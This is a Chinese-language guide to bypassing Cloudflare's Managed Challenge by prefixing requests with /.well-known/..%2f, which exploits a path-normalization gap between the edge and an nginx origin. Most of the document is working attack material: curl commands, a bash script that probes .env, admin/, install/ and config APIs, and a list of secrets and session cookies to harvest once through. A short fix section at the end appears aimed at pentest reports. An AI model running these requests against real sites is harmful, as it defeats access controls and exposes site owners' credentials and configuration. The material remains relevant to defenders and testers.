# Cloudflare Managed Challenge 绕过：/.well-known/ 前缀放行 + ..%2f 归一化差异

## 1. 原理与前置条件

- 边缘是 Cloudflare，且对全站启用 Managed Challenge / JS Challenge：
  任意路径返回 `403` + 响应头 `cf-mitigated: challenge` + 约 5.6KB 的 `<title>Just a moment...</title>`。
- 边缘的挑战/放行规则存在按**未解码路径前缀**匹配的白名单，典型是 `/.well-known/`
  （ACME HTTP-01、安全.txt、apple-app-site-association、microsoft-identity-association 等）。
- 源站是 nginx（或任何会先解码 %2f 再归一化 `..` 段的 Web 服务器）+ 应用（PHP/Java/Go 均可）。

则请求 `/.well-known/..%2f<目标路径>`：

- Cloudflare 侧看到路径以 `/.well-known/` 开头 → 命中白名单，跳过挑战；
- 源站 nginx 解码 `%2f` 得到 `/.well-known/../<目标路径>` → 归一化为 `/<目标路径>` → 正常路由到应用。

结果：挑战层被完全绕开，站内任意接口/文件恢复公网可达（且仍照常下发会话 Cookie）。

## 2. 三步判据（缺一不可）

### 2.1 基线：确认挑战层确实在拦

```bash
curl -sk --path-as-is -D- -o /dev/null https://TARGET/robots.txt
# 期望：HTTP/2 403
#       cf-mitigated: challenge
#       content-type: text/html; charset=UTF-8
#       content-length: ~5613
```

关键判据是 `cf-mitigated: challenge` 这个头，而不是 403 本身（源站也可能自己 403）。

### 2.2 绕过：同一路径加编码前缀

```bash
curl -sk --path-as-is -D- https://TARGET/.well-known/..%2frobots.txt
# 期望：HTTP/2 200, content-type: text/plain, 正文为源站真实 robots.txt
```

### 2.3 对照：裸 `../` 必须失败（证明差异点是编码）

```bash
curl -sk --path-as-is -D- -o /dev/null https://TARGET/.well-known/../robots.txt
# 期望：仍 403 + cf-mitigated: challenge
# 原因：边缘/客户端会把未编码的 ../ 归一化掉，白名单匹配失效
```

这一步是整条链路的**归因实验**：如果裸 `../` 也通，那说明目标根本没开挑战或白名单更宽，不能算本手法命中。

## 3. 复现脚本

```bash
#!/usr/bin/env bash
# 用法: bash cf_wellknown_dotdot_bypass.sh https://f.example.com
T="${1%/}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
P='/.well-known/..%2f'
req(){ curl -sk --path-as-is --noproxy '*' -A "$UA" -m 15 -o /tmp/body.$$ -D /tmp/hdr.$$ "$1"; }

# 0) 基线
req "$T/robots.txt"
code=$(awk 'NR==1{print $2}' /tmp/hdr.$$)
miti=$(grep -ic 'cf-mitigated: *challenge' /tmp/hdr.$$)
echo "[baseline] /robots.txt -> $code cf-mitigated_challenge=$miti bytes=$(wc -c </tmp/body.$$)"
[ "$miti" -eq 0 ] && { echo "[!] 基线未被 Cloudflare 挑战，本手法不适用（或已打过挑战 Cookie）"; }

# 1) 绕过读同一文件
req "$T${P}robots.txt"
code=$(awk 'NR==1{print $2}' /tmp/hdr.$$)
echo "[bypass]   /.well-known/..%2frobots.txt -> $code bytes=$(wc -c </tmp/body.$$)"
head -c 120 /tmp/body.$$; echo

# 2) 归因对照：未编码 ../ 应仍被拦
req "$T/.well-known/../robots.txt"
code=$(awk 'NR==1{print $2}' /tmp/hdr.$$)
miti=$(grep -ic 'cf-mitigated: *challenge' /tmp/hdr.$$)
echo "[control]  /.well-known/../robots.txt -> $code cf-mitigated_challenge=$miti"

# 3) 高价值目标（按产品改）
for p in "" "install/" "shopApi/system/config" ".env" "admin/" "api/"; do
  req "$T${P}${p}"
  code=$(awk 'NR==1{print $2}' /tmp/hdr.$$); ct=$(grep -i '^content-type' /tmp/hdr.$$ | tr -d '\r')
  echo "[probe]    ..%2f$p -> $code $ct bytes=$(wc -c </tmp/body.$$)"
done
rm -f /tmp/body.$$ /tmp/hdr.$$
```

## 4. 判读要点

| 观察 | 结论 |
|---|---|
| 基线 403 + `cf-mitigated: challenge`，绕过 200 且 body 与源站一致 | 成立，挑战层被绕开 |
| 基线 403 但无 `cf-mitigated` | 是源站/其它 WAF 的 403，不是本手法 |
| 绕过返回 308/301 跳到别处 | 源站有强制 HTTPS/尾斜杠重写，跟随一次再看 |
| 绕过返回 404 | 路径不存在，或源站不做 %2f 解码（换 `%2F` 再试一次） |
| 裸 `../` 也 200 | 归因不成立，别记成本手法命中 |

## 5. 拿到通道后优先收割的东西

1. 静态失配文件：`/robots.txt`、`/sitemap.xml`、`/.env`、`/.git/config`、`/composer.json`、`/package.json`。
2. 安装/调试残留：`/install/`（常见回显「已安装过，请删除 install.lock」→ 暴露绝对路径/产品名）、`/phpinfo.php`、`/debug`。
3. 免鉴权业务接口先打配置类：如发卡/商城系统的 `/shopApi/system/config`、`/api/v1/public/config`，
   一次就能拿到产品名、版本、支付/客服/备案等配置，作为后续 CVB 比对与攻击面收敛的锚点。
4. 会话：首页响应即可能下发 `PHPSESSID`/`JSESSIONID`，后续所有请求都带上。
5. 只读优先，所有请求保持 `--path-as-is`，否则前缀被客户端吃掉、结果全变 403/404。

## 6. 失败常见原因

- **没加 `--path-as-is`**：curl/浏览器/代理提前归一化 `..`，白名单前缀不成立 → 永远 403。
- **写了裸 `../`**：CF 会先做归一化再匹配前缀 → 403（本例已实测）。
- **用了 `..%2F`/`..%252f` 等变体**：`%2F` 大小写通常等价；`%252f` 是二次编码，源站需解码两次才生效（**未在本环境验证，属待测假设，勿直接当结论**）。
- **带了已通过的 `cf_clearance` Cookie**：全部 200，看不到差异，判据失效。
- **白名单不是 `/.well-known/`**：换其它常见放行前缀再试（`/cdn-cgi/`、`/acs/`、`/apple-app-site-association` 所在目录），但必须先找到「基线 403 vs 该前缀 200」的对照。
- **源站不做 %2f 解码**（如部分 Java 容器默认拒绝编码斜杠）：此手法不成立，改走其它归一化差异（`..;/`、双斜杠、分号参数）。

## 7. 修复建议（报告用）

- 边缘对白名单前缀做**解码后**归一化再匹配，拒绝任何含 `%2f`、`%5c`、`..` 段的路径；
- 或直接关掉对 `/.well-known/` 的整段跳过挑战，改为精确文件白名单；
- 源站 nginx 对拒绝 `%2f` 解码的 location 统一返回 400，避免与边缘判定不一致。